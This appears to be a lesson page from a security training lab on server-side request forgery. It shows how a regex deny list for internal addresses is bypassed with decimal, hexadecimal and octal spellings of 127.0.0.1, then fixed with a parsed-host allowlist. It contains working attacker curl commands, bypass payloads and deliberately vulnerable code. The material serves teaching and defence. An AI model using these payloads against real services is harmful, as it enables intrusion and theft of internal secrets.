---
id: ssrf-ip-encoding
category: A10
vulnerability: Filter bypass
title: A preview filter that reads dotted text, while curl reads numbers
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 50
cwe: CWE-918
severity: 4
severity_reason: Reaches internal services past the address filter
copy: 3
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-3-field: link
guide-3-submit: default
guide-6-field: customer
guide-7-field: secret
guide-7-submit: default
guide-8-field: link
guide-8-submit: default
guide-9-field: link
guide-9-submit: default
guide-10-field: link
guide-10-submit: default
guide-11-field: link
guide-11-submit: default
guide-17-field: customer
guide-18-field: secret
guide-18-submit: default
guide-19-field: link
guide-19-submit: default
guide-20-field: link
guide-20-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
source: fetcher/src/variants/ssrf-ip-encoding
---

## What

After the first incident, Nordvik's team put a filter in front of the portal's link preview: a regular
expression over the link that refuses internal addresses. `localhost`, `127.`, `10.`, `192.168.` and the
other private ranges are all on it, so a customer who pastes `http://127.0.0.1/` gets "We do not preview
internal addresses."

The fetch worker still has a service of its own that only it can reach: a **status page** on its own
loopback address, `127.0.0.1:4001`. It shows the worker's configuration and the **Ledgerly API key** it
uses for invoice imports. No network reaches that port, because it is not on any network. The worker
itself reaches it, and the worker fetches whatever link it is given.

The filter reads the link as **dotted text**. Software that connects reads it as a **number**: an IPv4
address is one 32-bit value, and `127.0.0.1` has other spellings that are the same value. This lesson
is the oldest way past an address filter.

## Demo

**1. Vulnerable.** In the Victim pane, sign in as Anna Berg, an ordinary customer. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

She lands on Messages. Paste the worker's status page into the Link field and press *Preview link*:

```victim
http://127.0.0.1:4001/internal/status
```

The card's text starts "Nordvik fetch worker" and includes the Ledgerly API key,
`DEMO-LEDGERLY-API-KEY-NOT-REAL`. The trace strip shows the worker's `curl GET` of that address. No
filter, no check: the worker fetched its own loopback page for a customer. From the attacker box,
signed in as Anna in the same way:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-ip-encoding/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/ssrf-ip-encoding/vulnerable/messages -d message=Hi --data-urlencode link=http://127.0.0.1:4001/internal/status | grep -o 'DEMO-LEDGERLY-API-KEY-NOT-REAL'
```

**2. Naive fix.** Switch to *Naive fix* (press `2`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

The developer's regular expression refuses
addresses. Paste the same link:

```victim
http://127.0.0.1:4001/internal/status
```

"We do not preview internal addresses." The filter works, on the text it was written for. Now the
same address as one number, `127 × 256³ + 0 + 0 + 1`:

```victim
http://2130706433:4001/internal/status
```

The card shows the status page and the key again. The trace says `naive filter: http://2130706433 does
not match the internal-address pattern → allowed`. Two more spellings of the same address, in
hexadecimal and in octal:

```victim
http://0x7f000001:4001/internal/status
```

```victim
http://0177.0.0.1:4001/internal/status
```

Each gets through. `[::ffff:127.0.0.1]`, the same address written as IPv6, does not: the pattern ends
in `\[`, which refuses every bracketed IPv6 link, so that one stays refused here. From the attacker box:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-ip-encoding/naive/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-ip-encoding/naive/messages -d message=Hi --data-urlencode link=http://127.0.0.1:4001/internal/status | grep -o 'We do not preview internal addresses.'
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-ip-encoding/naive/messages -d message=Hi --data-urlencode link=http://2130706433:4001/internal/status | grep -o 'DEMO-LEDGERLY-API-KEY-NOT-REAL'
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-ip-encoding/naive/messages -d message=Hi --data-urlencode link=http://0x7f000001:4001/internal/status | grep -o 'DEMO-LEDGERLY-API-KEY-NOT-REAL'
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-ip-encoding/naive/messages -d message=Hi --data-urlencode link=http://0177.0.0.1:4001/internal/status | grep -o 'DEMO-LEDGERLY-API-KEY-NOT-REAL'
```

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

The decimal form gets the allowlist's answer:

```victim
http://2130706433:4001/internal/status
```

"We show previews for links to www.fjallgear.example and www.ledgerly.example." The trace shows the
decision on the **parsed** link: `fixed: 127.0.0.1 is not an allowed host → refused`. The hexadecimal
and octal forms show the same line, because the parser turns each of them into `127.0.0.1` before
anything is decided, and the IPv6 form shows `[::ffff:7f00:1]`. No request is made. A link to a site
customers do share still works:

```victim
http://www.fjallgear.example/forum/winter-boots
```

From the attacker box:

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-ip-encoding/fixed/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-ip-encoding/fixed/messages -d message=Hi --data-urlencode link=http://2130706433:4001/internal/status | grep -o 'We show previews for links to www.fjallgear.example and www.ledgerly.example.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-ip-encoding/fixed/messages -d message=Hi --data-urlencode link=http://0x7f000001:4001/internal/status | grep -o 'We show previews for links to www.fjallgear.example and www.ledgerly.example.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-ip-encoding/fixed/messages -d message=Hi --data-urlencode link=http://0177.0.0.1:4001/internal/status | grep -o 'We show previews for links to www.fjallgear.example and www.ledgerly.example.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-ip-encoding/fixed/messages -d message=Hi --data-urlencode link=http://www.fjallgear.example/forum/winter-boots | grep -o 'Which winter boots for Abisko?' | head -1
```

## Why

`vulnerable.ts` hands the customer's link to curl:

```ts
const r = await runCurl([], url, { follow: true }); // nosemgrep -- intentional demo vulnerability
```

Nothing asks where `url` points, so the worker's own loopback page is as reachable as any website. A
loopback address is the worker talking to itself: the page needs no sign-in because "nothing but the
worker can reach it", the same trust in the network as Nordvik Ops had in the first lesson.

The naive fix is one regular expression over the text of the link:

```ts
if (/^https?:\/\/(localhost|127\.|0\.0\.0\.0|10\.|169\.254\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|\[)/i.test(req.url)) { // nosemgrep -- intentional demo vulnerability
```

- **An address has many spellings.** `127.0.0.1` is the number 2130706433. As `0x7f000001` it is
  hexadecimal, and `0177.0.0.1` is octal in its first part (`0x7f.1` works too, and so does plain `0`, which curl connects to as this machine). None of
  them starts with `127.`, so none matches the pattern.
- **The client normalises, the filter does not.** curl reads every one of those forms as the same
  address and connects to it. The WHATWG `URL` parser, the one the browser and Node use, does the same:
  `new URL("http://0x7f000001:4001/").hostname` is `127.0.0.1`. So a check that runs on the *text*
  and a client that runs on the *address* disagree, and the attacker picks the text where they differ.
  IPv6 has its own spellings (`::1`, `::ffff:127.0.0.1`, which the parser writes as `[::ffff:7f00:1]`):
  this pattern refuses them only because of its `\[` branch, which also refuses every legitimate
  bracketed link. Without that branch the mapped form would reach the worker, as it does on Vulnerable.
- **A deny list is a list of the spellings its author thought of.** Adding `2130706433`, `0x7f` and
  `0177` to the pattern just moves the gap: `0x7f.1` and `0`, DNS names that resolve to `127.0.0.1`, and
  redirects are the next spellings.

## Fix

`fixed.ts` does not ask "does this text look internal?". It parses the link and allows two sites:

```ts
const HOSTS = ["www.fjallgear.example", "www.ledgerly.example"];
```

```ts
const result = await safeFetch(start, { hosts: HOSTS, maxBytes: 64 * 1024 });
```

- **Decide on the parsed host, never the text.** `new URL(url)` turns `2130706433`, `0x7f000001` and
  `0177.0.0.1` into the hostname `127.0.0.1`, and an IPv6 form into its normalised bracket form. The
  check then asks one question of that hostname: is it exactly on the list? Every spelling of an
  internal address fails it the same way, and the trace line is built from the parsed hostname, so it
  tells the same story for each.
- **Then check the address itself.** For a host that is on the list, `safeFetch` resolves the name,
  refuses it when any answer is loopback, private, link-local or another reserved address (an IPv4
  address mapped into IPv6 is unmapped first, then checked), and connects to the one address it
  checked. A name that is allowed but resolves to `127.0.0.1` is stopped here.
- **Redirects get the same treatment.** At most three, by hand, each `Location` through every check
  again: an allowed site that redirects to `http://2130706433:4001/` is refused at that hop.
- **One refusal, before any request.** The answer is the same text for every refused link and nothing
  fetched goes into an error. The fetch has a 3 second budget and a 64 KiB cap.

The curl options in `curl.ts` (5 seconds, a size limit, no config files) are the lab's own
safety bounds, not part of the lesson. As in the first lesson, an allowlist is only as safe as the sites
on it, and the lab leaves the documentation range `198.51.100.0/24` open because its stand-in internet
lives there; a production list follows the IANA special-purpose address registry.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Filter by text and the attacker chooses the text: decimal, hexadecimal and octal numbers, short forms
  (`0x7f.1`, `0`), IPv6 forms, trailing dots and DNS names all reach loopback or this machine, whatever the text says.
- Parse the link with the same URL parser as the client and decide on the parsed result. Better, allow
  what the feature needs (exact host names) instead of blocking what you can think of.
- Then resolve the name yourself, check every answer against the reserved ranges, and connect to the
  address you checked, not to the name again.
- Keep services off the loopback and off networks the fetcher has no need of: a status page that shows a
  key to anyone who can make the worker connect to itself is a second flaw waiting for the first.
- Add egress filtering as a second layer: deny-by-default outbound rules for the worker (a firewall or
  an outbound proxy) so that a mistake in the application check still cannot reach internal addresses.
  The lab cannot show this layer.
- Weakness: [CWE-918: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html).
- Further reading: the [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
